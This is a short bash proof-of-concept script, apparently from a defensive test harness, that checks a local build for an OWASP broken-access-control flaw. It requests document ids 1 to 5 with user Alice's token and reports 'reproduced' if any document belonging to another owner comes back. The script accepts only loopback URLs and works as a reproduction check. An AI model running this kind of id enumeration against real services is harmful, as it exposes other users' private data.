#!/usr/bin/env bash
# Blue case owasp-001: single-target PoC variant "enumerate_ids".
# Alice walks ids 1-5 and gets any document she does not own.
#
# Usage: enumerate_ids.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
for id in 1 2 3 4 5; do
  ATTACK=$(req -H 'Authorization: Bearer tok_alice' "$BASE/api/documents/$id") || verdict inconclusive
  echo "$ATTACK" | grep -q '"owner_id":[02-9][,}]' && verdict reproduced
done
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
